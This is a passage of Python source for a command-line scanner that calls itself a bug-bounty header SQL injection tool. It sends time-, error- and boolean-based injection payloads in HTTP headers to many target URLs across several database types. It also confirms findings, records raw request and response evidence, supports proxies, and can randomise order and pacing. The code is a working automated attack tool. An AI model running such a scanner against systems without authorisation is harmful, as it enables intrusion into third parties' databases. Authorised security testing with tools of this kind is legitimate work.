                    state = (verification or {}).get("state", "ok")
                    reason = verdict
                    if isinstance(verification, dict) and gate_meta:
                        verification["candidate_gate"] = gate_meta
            else:
                reason = "no-candidate"
            if (verdict in ("clean", "candidate-false-positive")
                    and not getattr(args, "allow_status_change", False)
                    and baseline.get("status") != attack.get("status")):
                if isinstance(verification, dict):
                    verification["baseline_status"] = baseline.get("status")
                    verification["attack_status"] = attack.get("status")
                    verification["status_changed"] = True
                else:
                    verification = {
                        "baseline_status": baseline.get("status"),
                        "attack_status": attack.get("status"),
                        "status_changed": True,
                    }
                verdict = "unverified-status"
                state = "ok"
                reason = "attack-status"
            records.append({
                "mode": "time", "url": url, "method": method, "header": header,
                "dbms": dbms, "encoder": encoder, "payload": attack_value,
                "variant": variant,
                "baseline": record_result(baseline, args),
                "attack": record_result(attack, args),
                "baseline_status": baseline.get("status"),
                "baseline_500": baseline.get("status") == 500,
                "coverage": ("all" if args.all_payloads else "first"),
                "config": getattr(args, "config_hash", ""),
                "state": state, "reason": reason,
                "verdict": verdict, "verification": verification,
            })
    if args.all_payloads and getattr(args, "require_second_template", True):
        time_confirmed = [r for r in records
                          if r.get("mode") == "time" and r.get("verdict") == "confirmed"]
        if len(time_confirmed) < 2:
            for r in time_confirmed:
                verification = r.get("verification") or {}
                body_check = verification.get("body_check", "")
                baseline_500 = verification.get("baseline_500", False)
                if baseline_500:
                    r["verdict"] = "unverified-status"
                    r["reason"] = "single-template-baseline-500"
                    verification["cross_template"] = len(time_confirmed)
                elif body_check.startswith("skipped"):
                    r["verdict"] = "unverified-dynamic"
                    r["reason"] = "single-template-dynamic"
                    verification["cross_template"] = len(time_confirmed)
    if error_mode:
        err_all = error_payloads_for(header)
        err_selected = err_all if getattr(args, "all_error_payloads", False) else err_all[:3]
        err_control = ip_prefixed("nvn") if header in IP_HEADERS else "nvn"
        verdict, verification = verify_error(url, method, header, encoder,
                                             static_headers, baseline, args,
                                             payloads=err_selected,
                                             control_value=err_control)
        err_state = (verification or {}).get("state", "ok")
        records.append({
            "mode": "error", "url": url, "method": method, "header": header,
            "dbms": dbms, "encoder": encoder, "payload": "error-payload-set",
            "baseline": record_result(baseline, args), "attack": None,
            "baseline_status": baseline.get("status"),
            "baseline_500": baseline.get("status") == 500,
            "coverage": ("all" if getattr(args, "all_error_payloads", False) else "first3"),
            "config": getattr(args, "config_hash", ""),
            "state": err_state, "reason": verdict,
            "verdict": verdict, "verification": verification,
        })
    if boolean_mode:
        verdict, verification = verify_boolean(url, method, header, encoder,
                                               static_headers, args,
                                               pairs=boolean_pairs_for(header))
        payload = verification.get("true_payload") if isinstance(verification, dict) else None
        bool_state = (verification or {}).get("state", "ok")
        records.append({
            "mode": "boolean", "url": url, "method": method, "header": header,
            "dbms": dbms, "encoder": encoder, "payload": payload,
            "baseline": record_result(baseline, args), "attack": None,
            "baseline_status": baseline.get("status"),
            "baseline_500": baseline.get("status") == 500,
            "coverage": ("boolall" if getattr(args, "all_boolean_pairs", False) else "default"),
            "config": getattr(args, "config_hash", ""),
            "state": bool_state, "reason": verdict,
            "verdict": verdict, "verification": verification,
        })
    return records


def generate_urls(targets, paths, urls_file):
    urls = []
    if urls_file:
        with open(urls_file, "r", encoding="utf-8") as fh:
            for line in fh:
                u = normalize_target(line)
                if u:
                    urls.append(u)
    for target in targets:
        for path in paths:
            urls.append(target + path)
    seen = set()
    out = []
    for u in urls:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out


def load_done(path):
    done = set()
    try:
        with open(path, "r", encoding="utf-8") as fh:
            for line in fh:
                try:
                    r = json.loads(line)
                    if r.get("state", "") != "ok":
                        continue
                    verdict = r.get("verdict", "")
                    if verdict == "untested" or verdict.startswith("unverified"):
                        continue
                    done.add((r.get("url"), r.get("method"), r.get("header"),
                              r.get("dbms"), r.get("encoder"), r.get("mode"),
                              r.get("coverage", ""), r.get("config", "")))
                except Exception:
                    pass
    except FileNotFoundError:
        pass
    return done


def coverage_done(done, base, mode, desired, config):
    covers = {
        "first": ("first", "all"),
        "all": ("all",),
        "first3": ("first3", "all"),
        "default": ("default", "boolall"),
        "boolall": ("boolall",),
    }
    return any(base + (mode, cov, config) in done for cov in covers.get(desired, (desired,)))


def save_evidence(rec, static_headers, args):
    """Consolidated raw evidence for a confirmed/error-probable finding."""
    try:
        os.makedirs(args.evidence_dir, mode=0o700, exist_ok=True)
        try:
            os.chmod(args.evidence_dir, 0o700)
        except OSError:
            pass
        url = rec.get("url")
        method = rec.get("method")
        header = rec.get("header")
        encoder = rec.get("encoder") or "raw"
        mode = rec.get("mode") or ""
        config = rec.get("config") or getattr(args, "config_hash", "")
        payload = rec.get("payload") or ""
        if mode == "error":
            hits = [s.get("payload")
                    for s in (rec.get("verification") or {}).get("samples", [])
                    if s.get("hit")]
            payload = encode_value(hits[0] if hits else ERROR_PAYLOADS[0], encoder)
        key = hashlib.sha1(
            ("%s|%s|%s|%s|%s|%s|%s|%s" % (url, method, header, rec.get("dbms"),
                                           encoder, mode, payload, config)).encode()
        ).hexdigest()[:16]
        path = os.path.join(args.evidence_dir, "finding_" + key + ".txt")
        baseline = probe(url, method, header, encode_value(BASE_HEADERS[header], encoder),
                         static_headers, args, capture=True)
        attack = probe(url, method, header, payload, static_headers, args, capture=True)

        def fmt(label, r):
            lines = [label, "ok=%s status=%s elapsed=%s len=%s hash=%s" % (
                r.get("ok"), r.get("status"), r.get("elapsed"), r.get("len"), r.get("hash"))]
            if r.get("req_headers"):
                lines.append("BURP_REQUEST:")
                lines.append(burp_request(method, url, r.get("req_headers"), r.get("req_body")))
            if r.get("headers"):
                lines.append("RESPONSE_HEADERS=" + json.dumps(r.get("headers"), ensure_ascii=False)[:8000])
            if r.get("text"):
                lines.append("RESPONSE_BODY=" + r.get("text")[:args.max_body])
            return "\n".join(lines)

        with open(path, "w", encoding="utf-8") as fh:
            fh.write(
                "url=%s\nmethod=%s\nheader=%s\nencoder=%s\ndbms=%s\nmode=%s\nconfig=%s\nverdict=%s\npayload=%s\nverification=%s\n\n"
                % (url, method, header, encoder, rec.get("dbms"), rec.get("mode"),
                   config, rec.get("verdict"), payload,
                   json.dumps(rec.get("verification"), ensure_ascii=False))
            )
            fh.write(fmt("BASELINE", baseline))
            fh.write("\n\n")
            fh.write(fmt("ATTACK", attack))
            fh.write("\n")
        os.chmod(path, 0o600)
        log("[evidence] " + path)
    except Exception as exc:
        log("[evidence] failed: %s" % exc)


def save_boolean_evidence(rec, static_headers, args):
    """Raw evidence for a boolean-probable finding."""
    try:
        os.makedirs(args.evidence_dir, mode=0o700, exist_ok=True)
        try:
            os.chmod(args.evidence_dir, 0o700)
        except OSError:
            pass
        url = rec.get("url")
        method = rec.get("method")
        header = rec.get("header")
        encoder = rec.get("encoder") or "raw"
        config = rec.get("config") or getattr(args, "config_hash", "")
        pair = (rec.get("verification") or {}).get("pair", "")
        key = hashlib.sha1(
            ("%s|%s|%s|%s|boolean|%s|%s" % (url, method, header, encoder, config, pair)).encode()
        ).hexdigest()[:16]
        path = os.path.join(args.evidence_dir, "finding_boolean_" + key + ".txt")
        benign = encode_value(BASE_HEADERS[header], encoder)
        true_p = encode_value(rec.get("payload") or "", encoder)
        false_p = encode_value((rec.get("verification") or {}).get("false_payload") or "", encoder)
        b = probe(url, method, header, benign, static_headers, args, capture=True)
        t = probe(url, method, header, true_p, static_headers, args, capture=True)
        f = probe(url, method, header, false_p, static_headers, args, capture=True)

        def fmt(label, r):
            lines = [label, "ok=%s status=%s elapsed=%s len=%s hash=%s" % (
                r.get("ok"), r.get("status"), r.get("elapsed"), r.get("len"), r.get("hash"))]
            if r.get("req_headers"):
                lines.append("BURP_REQUEST:")
                lines.append(burp_request(method, url, r.get("req_headers"), r.get("req_body")))
            if r.get("headers"):
                lines.append("RESPONSE_HEADERS=" + json.dumps(r.get("headers"), ensure_ascii=False)[:8000])
            if r.get("text"):
                lines.append("RESPONSE_BODY=" + r.get("text")[:args.max_body])
            return "\n".join(lines)

        with open(path, "w", encoding="utf-8") as fh:
            fh.write(
                "url=%s\nmethod=%s\nheader=%s\nencoder=%s\ndbms=%s\nmode=boolean\nconfig=%s\npair=%s\nverdict=%s\n"
                "true_payload=%s\nfalse_payload=%s\nverification=%s\n\n"
                % (url, method, header, encoder, rec.get("dbms"), config, pair,
                   rec.get("verdict"), true_p, false_p,
                   json.dumps(rec.get("verification"), ensure_ascii=False))
            )
            fh.write(fmt("BASELINE", b))
            fh.write("\n\n")
            fh.write(fmt("TRUE", t))
            fh.write("\n\n")
            fh.write(fmt("FALSE", f))
            fh.write("\n")
        os.chmod(path, 0o600)
        log("[evidence] " + path)
    except Exception as exc:
        log("[evidence] failed: %s" % exc)


def estimate_base_requests(jobs, args):
    """Guaranteed/base requests per job (verification is extra)."""
    total = 0
    for (_u, _m, header, dbms, _e) in jobs:
        has_mode = False
        n = 0
        if args.time_based:
            has_mode = True
            n += len(time_variants(header, dbms)) if args.all_payloads else 1
        if args.error_based and dbms == args.primary_dbms:
            has_mode = True
            n += len(error_payloads_for(header)) if getattr(args, "all_error_payloads", False) else 3
            n += 1  # control (worst case)
        if getattr(args, "boolean_based", False) and dbms == args.primary_dbms:
            has_mode = True
            n += max(1, getattr(args, "boolean_rounds", 3)) * 3 * len(boolean_pairs_for(header))
        if has_mode:
            n += 1  # shared baseline
            total += n
    return total


def persist_records(recs, args):
    """Write records immediately (per combination), not at host completion."""
    if not recs:
        return
    with WRITE_LOCK:
        with open(args.out, "a", encoding="utf-8") as fh:
            for rec in recs:
                fh.write(json.dumps(rec, ensure_ascii=False) + "\n")
        if args.vuln:
            with open(args.vuln, "a", encoding="utf-8") as fh:
                for rec in recs:
                    if rec["verdict"] == "confirmed":
                        fh.write("%s | %s | %s | %s | %s | %s | %s\n" % (
                            rec["url"], rec["method"], rec["header"], rec["dbms"],
                            rec["encoder"], rec["verdict"],
                            json.dumps(rec.get("verification"))))
        if args.leads:
            with open(args.leads, "a", encoding="utf-8") as fh:
                for rec in recs:
                    if rec["verdict"] in ("error-probable", "error-possible", "boolean-probable"):
                        fh.write("%s | %s | %s | %s | %s | %s | %s\n" % (
                            rec["url"], rec["method"], rec["header"], rec["dbms"],
                            rec["encoder"], rec["verdict"],
                            json.dumps(rec.get("verification"))))
        if args.unverified:
            with open(args.unverified, "a", encoding="utf-8") as fh:
                for rec in recs:
                    verdict = rec.get("verdict", "")
                    if verdict == "untested" or verdict.startswith("unverified"):
                        fh.write("%s | %s | %s | %s | %s | %s | %s | %s | %s\n" % (
                            rec.get("url"), rec.get("method"), rec.get("header"),
                            rec.get("dbms"), rec.get("encoder"), verdict,
                            rec.get("state", ""), rec.get("reason", ""),
                            json.dumps(rec.get("verification"))))
        if args.full_jsonl:
            try:
                os.chmod(args.out, 0o600)
            except OSError:
                pass


def ensure_parent(path):
    if not path:
        return
    parent = os.path.dirname(os.path.abspath(path))
    if parent:
        os.makedirs(parent, exist_ok=True)


def validate_output_paths(args, p):
    if not args.out:
        p.error("--out must not be empty")
    if not args.evidence_dir:
        p.error("--evidence-dir must not be empty")
    entries = [("--out", args.out), ("--vuln", args.vuln), ("--leads", args.leads),
               ("--unverified", args.unverified)]
    seen = {}
    for flag, path in entries:
        if not path:
            continue
        real = os.path.realpath(os.path.abspath(path))
        if os.path.isdir(real):
            p.error("%s is a directory: %s" % (flag, path))
        if real in seen:
            p.error("%s and %s point to the same path: %s" % (seen[real], flag, path))
        seen[real] = flag
    ev = os.path.realpath(os.path.abspath(args.evidence_dir))
    if os.path.isfile(ev):
        p.error("--evidence-dir is a file: %s" % args.evidence_dir)
    if ev in seen:
        p.error("--evidence-dir conflicts with %s: %s" % (seen[ev], args.evidence_dir))


def main():
    p = argparse.ArgumentParser(description="Bug-bounty header SQLi scanner (multi-path, multi-DBMS, time+error+boolean, full evidence).")
    p.add_argument("-f", "--file", help="targets file (host or base URL per line)")
    p.add_argument("--urls-file", help="full URLs file (crawl/wayback); tested as-is")
    p.add_argument("--paths", default=",".join(DEFAULT_PATHS), help="comma-separated paths")
    p.add_argument("--paths-file", help="file with one path per line (overrides --paths)")
    p.add_argument("--methods", default=",".join(DEFAULT_METHODS))
    p.add_argument("--headers", default=",".join(DEFAULT_HEADERS))
    p.add_argument("--dbms", default="mysql", help="mysql,postgres,mssql,oracle")
    p.add_argument("--encoders", default="raw", help="raw,url,double")
    p.add_argument("--header", action="append", default=[], help="static header 'K: V' (auth/cookie/...)")
    p.add_argument("--header-file", action="append", default=[], help="file with static 'K: V' headers")
    p.add_argument("--cookie", help="Cookie header value (argv; prefer --cookie-file)")
    p.add_argument("--cookie-file", help="file containing the Cookie header value")
    p.add_argument("--data", help="raw body for POST/PUT/PATCH (overrides the default form body)")
    p.add_argument("--json-body", help="JSON body for POST/PUT/PATCH (sets Content-Type: application/json)")
    p.add_argument("--proxy", help="HTTP(S) proxy for Burp/ZAP, e.g. http://127.0.0.1:8080")
    p.add_argument("--time-based", action="store_true", default=True)
    p.add_argument("--no-time", dest="time_based", action="store_false")
    p.add_argument("--error-based", action="store_true", default=False)
    p.add_argument("--boolean-based", action="store_true",
                   help="simple boolean-based blind payload pairs (report-inspired)")
    p.add_argument("--boolean-rounds", type=int, default=3,
                   help="rounds per boolean payload pair")
    p.add_argument("--all-boolean-pairs", action="store_true",
                   help="test all boolean pairs instead of stopping at the first match")
    p.add_argument("--all-time-templates", "--all-payloads", dest="all_payloads",
                   action="store_true",
                   help="test all time templates per DBMS (alias: --all-payloads)")
    p.add_argument("--all-error-payloads", action="store_true",
                   help="test all error payloads (standard + IP-prefixed for IP headers)")
    p.add_argument("--follow-redirects", action="store_true", default=False)
    p.add_argument("--threads", type=int, default=4, help="parallel hosts (each host sequential)")
    p.add_argument("--delay", type=float, default=0.2)
    p.add_argument("--jitter", type=float, default=0.1)
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--verify-rounds", type=int, default=5)
    p.add_argument("--candidate-samples", type=int, default=2,
                   help="extra attack samples before full verification")
    p.add_argument("--candidate-baseline-samples", type=int, default=1,
                   help="extra baseline samples before full verification")
    p.add_argument("--candidate-delta", type=float, default=3.5)
    p.add_argument("--candidate-min", type=float, default=4.5)
    p.add_argument("--confirm-delta", type=float, default=3.5)
    p.add_argument("--confirm-ratio", type=float, default=1.2)
    p.add_argument("--negative-tolerance", type=float, default=1.5)
    p.add_argument("--allow-status-change", action="store_true",
                   help="do not require baseline/attack status equality for time confirmation")
    p.add_argument("--allow-dynamic-body", action="store_true",
                   help="allow body changes; require length tolerance instead of body hash")
    p.add_argument("--body-len-tolerance", type=float, default=0.1,
                   help="allowed body length delta when --allow-dynamic-body")
    p.add_argument("--no-second-template", dest="require_second_template", action="store_false",
                   help="disable second independent time-template confirmation")
    p.set_defaults(require_second_template=True)
    p.add_argument("--no-stop-on-blocked", dest="stop_on_blocked", action="store_false",
                   help="continue host after 429/502/503/504 (default: stop host, resume later)")
    p.set_defaults(stop_on_blocked=True)
    p.add_argument("--out", default="header_sqli_results.jsonl")
    p.add_argument("--vuln", default="header_sqli_confirmed.txt")
    p.add_argument("--leads", default="header_sqli_leads.txt",
                   help="error-probable / boolean-probable leads output (separate from confirmed)")
    p.add_argument("--unverified", default="header_sqli_unverified.txt",
                   help="untested/unverified records (blocked/404/redirect/network/probe errors)")
    p.add_argument("--evidence-dir", default="header_sqli_evidence", help="raw evidence dir (0700, files 0600)")
    p.add_argument("--capture-all", action="store_true", help="save raw request+response for EVERY probe")
    p.add_argument("--full-jsonl", action="store_true", help="include response bodies/headers in JSONL (sensitive, large)")
    p.add_argument("--max-body", type=int, default=200000, help="max response chars stored per evidence body")
    p.add_argument("--randomize", action="store_true", help="shuffle host/job order (original tool behavior)")
    p.add_argument("--seed", type=int, help="random seed for --randomize (reproducible order)")
    p.add_argument("--timestamp", action="store_true",
                   help="append YYYYmmdd-HHMMSS to --out, --vuln, --leads, and --unverified")
    p.add_argument("--max-jobs", type=int, default=200000, help="refuse larger scans unless --force (0=unlimited)")
    p.add_argument("--force", action="store_true")
    p.add_argument("--resume", action="store_true")
    p.add_argument("--dry-run", action="store_true")
    args = p.parse_args()

    if not args.file and not args.urls_file:
        p.error("provide -f targets and/or --urls-file")

    if args.timeout <= 0:
        p.error("--timeout must be > 0")

    if args.time_based and args.timeout < 9.0:
        log("[warn] --timeout %.1fs is below SLEEP(6)+margin; using 9.0s to avoid false negatives"
            % args.timeout)
        args.timeout = 9.0

    if args.timestamp:
        stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
        args.out = timestamp_path(args.out, stamp)
        args.vuln = timestamp_path(args.vuln, stamp)
        if args.leads:
            args.leads = timestamp_path(args.leads, stamp)
        if args.unverified:
            args.unverified = timestamp_path(args.unverified, stamp)
        if args.resume:
            log("[warn] --timestamp with --resume uses a new output name; previous run may not be found")

    validate_output_paths(args, p)

    if args.randomize:
        random.seed(args.seed) if args.seed is not None else random.seed()

    targets = []
    if args.file:
        with open(args.file, "r", encoding="utf-8") as fh:
            targets = [t for t in (normalize_target(line) for line in fh
                                   if line.strip() and not line.lstrip().startswith("#")) if t]
    if args.paths_file:
        with open(args.paths_file, "r", encoding="utf-8") as fh:
            raw_paths = [line.strip() for line in fh
                         if line.strip() and not line.lstrip().startswith("#")]
    else:
        raw_paths = [x.strip() for x in args.paths.split(",") if x.strip()]
    paths = [p if p.startswith("/") else "/" + p for p in raw_paths]
    if targets and not paths and not args.urls_file:
        p.error("--paths/--paths-file produced no paths")
    methods = [m.strip().upper() for m in args.methods.split(",") if m.strip()]
    headers = [h.strip() for h in args.headers.split(",") if h.strip()]
    dbms_list = [d.strip().lower() for d in args.dbms.split(",") if d.strip()]
    encoders = [e.strip().lower() for e in args.encoders.split(",") if e.strip()]
    if not methods:
        p.error("--methods must not be empty")
    if not headers:
        p.error("--headers must not be empty")
    if not dbms_list:
        p.error("--dbms must not be empty")
    if not encoders:
        p.error("--encoders must not be empty")
    for d in dbms_list:
        if d not in DBMS_TIME:
            p.error("unknown dbms: %s" % d)
    for e in encoders:
        if e not in ("raw", "url", "double"):
            p.error("unknown encoder: %s" % e)
    for h in headers:
        if h not in BASE_HEADERS:
            p.error("unknown header: %s" % h)
    args.primary_dbms = dbms_list[0]

    static_headers = {}
    for item in args.header:
        if ":" in item:
            k, v = item.split(":", 1)
            static_headers[k.strip()] = v.strip()
    for hf in args.header_file:
        with open(hf, "r", encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if not line or line.startswith("#") or ":" not in line:
                    continue
                k, v = line.split(":", 1)
                static_headers[k.strip()] = v.strip()
    if args.cookie_file:
        with open(args.cookie_file, "r", encoding="utf-8") as fh:
            static_headers["Cookie"] = fh.read().strip()
    if args.cookie:
        static_headers["Cookie"] = args.cookie

    args.config_hash = build_config_hash(args, static_headers)

    urls = generate_urls(targets, paths, args.urls_file)
    jobs = [(u, m, h, d, e) for u in urls for m in methods for h in headers
            for d in dbms_list for e in encoders]
    planned = estimate_base_requests(jobs, args)

    if args.dry_run:
        for j in jobs:
            print("%s | %s | %s | %s | %s" % j)
        print("planned jobs: %d (base requests=%d)" % (len(jobs), planned))
        print("modes: time=%s error=%s boolean=%s all_time=%s all_error=%s"
              % (args.time_based, args.error_based,
                 getattr(args, "boolean_based", False),
                 args.all_payloads, getattr(args, "all_error_payloads", False)))
        if args.time_based:
            per_candidate = max(1, args.verify_rounds) * 5
            if getattr(args, "require_second_template", True) and not args.all_payloads:
                per_candidate *= 2
            print("verification adds up to %d requests per time candidate" % per_candidate)
            gate_attacks = max(0, getattr(args, "candidate_samples", 2))
            gate_bases = max(0, getattr(args, "candidate_baseline_samples", 1))
            if gate_attacks or gate_bases:
                print("candidate gate adds %d attack + %d baseline per candidate"
                      % (gate_attacks, gate_bases))
        return 0
    if args.max_jobs and planned > args.max_jobs and not args.force:
        p.error("planned requests %d exceed --max-jobs %d; narrow paths/methods/headers or pass --force"
                % (planned, args.max_jobs))

    try:
        for path in (args.out, args.vuln, args.leads, args.unverified):
            ensure_parent(path)
    except OSError as exc:
        p.error("cannot create output directory: %s" % exc)

    done = load_done(args.out) if args.resume else set()
    if not args.resume:
        open(args.out, "w", encoding="utf-8").close()
    if args.vuln and not args.resume:
        open(args.vuln, "w", encoding="utf-8").close()
    if args.leads and not args.resume:
        open(args.leads, "w", encoding="utf-8").close()
    if args.unverified and not args.resume:
        open(args.unverified, "w", encoding="utf-8").close()

    log("HeaderSQLiScan v2: urls=%d jobs=%d planned=%d dbms=%s encoders=%s time=%s error=%s capture_all=%s full_jsonl=%s randomize=%s"
        % (len(urls), len(jobs), planned, ",".join(dbms_list), ",".join(encoders),
           args.time_based, args.error_based, args.capture_all, args.full_jsonl, args.randomize))

    by_host = {}
    for job in jobs:
        host = urllib.parse.urlsplit(job[0]).netloc.lower()
        by_host.setdefault(host, []).append(job)

    hosts = list(by_host.keys())
    if args.randomize:
        random.shuffle(hosts)
        for host in hosts:
            random.shuffle(by_host[host])

    def run_host(host, host_jobs):
        results = []
        for (u, method, header, dbms, encoder) in host_jobs:
            error_mode = args.error_based and dbms == args.primary_dbms
            boolean_mode = getattr(args, "boolean_based", False) and dbms == args.primary_dbms
            if not args.time_based and not error_mode and not boolean_mode:
                continue
            modes = []
            if args.time_based:
                modes.append(("time", "all" if args.all_payloads else "first"))
            if error_mode:
                modes.append(("error", "all" if getattr(args, "all_error_payloads", False) else "first3"))
            if boolean_mode:
                modes.append(("boolean", "boolall" if getattr(args, "all_boolean_pairs", False) else "default"))
            base_key = (u, method, header, dbms, encoder)
            run_modes = [m for m, c in modes
                         if not coverage_done(done, base_key, m, c, args.config_hash)]
            if not run_modes:
                continue
            try:
                recs = scan_combination(u, method, header, dbms, encoder,
                                        static_headers, args, run_modes=set(run_modes))
            except Exception as exc:
                log("[%s] ERROR %s" % (u, exc))
                continue
            results.extend(recs)
            persist_records(recs, args)
            for rec in recs:
                if rec["verdict"] in ("confirmed", "error-probable", "boolean-probable"):
                    log("[!!] %s %s header=%s dbms=%s enc=%s -> %s" % (
                        u, rec["method"], rec["header"], rec["dbms"], rec["encoder"], rec["verdict"]))
                    if rec["mode"] == "boolean":
                        save_boolean_evidence(rec, static_headers, args)
                    else:
                        save_evidence(rec, static_headers, args)
            if getattr(args, "stop_on_blocked", True):
                stop_rec = next((r for r in recs
                                 if r.get("state") in ("rate-limited", "unavailable")), None)
                if stop_rec:
                    log("[stop] %s %s -> %s; remaining host jobs skipped "
                        "(resume later or --no-stop-on-blocked)"
                        % (stop_rec.get("url"), stop_rec.get("mode"),
                           stop_rec.get("state")))
                    break
        return results

    all_results = []
    with ThreadPoolExecutor(max_workers=max(1, args.threads)) as pool:
        futures = {pool.submit(run_host, host, by_host[host]): host for host in hosts}
        for fut in as_completed(futures):
            host = futures[fut]
            try:
                recs = fut.result()
            except Exception as exc:
                log("[%s] FATAL %s" % (host, exc))
                continue
            all_results.extend(recs)

    confirmed = [r for r in all_results if r.get("verdict") == "confirmed"]
    errors = [r for r in all_results if r.get("verdict") == "error-probable"]
    possibles = [r for r in all_results if r.get("verdict") == "error-possible"]
    booleans = [r for r in all_results if r.get("verdict") == "boolean-probable"]
    untested = [r for r in all_results if r.get("verdict") == "untested"]
    unverified = [r for r in all_results
                  if str(r.get("verdict", "")).startswith("unverified")]
    baseline500 = [r for r in all_results if r.get("baseline_500")]
    log("Done. attempts=%d confirmed=%d error-probable=%d error-possible=%d "
        "boolean-probable=%d untested=%d unverified=%d baseline500=%d out=%s"
        % (len(all_results), len(confirmed), len(errors), len(possibles),
           len(booleans), len(untested), len(unverified), len(baseline500), args.out))
    return 0


if __name__ == "__main__":
    sys.exit(main())
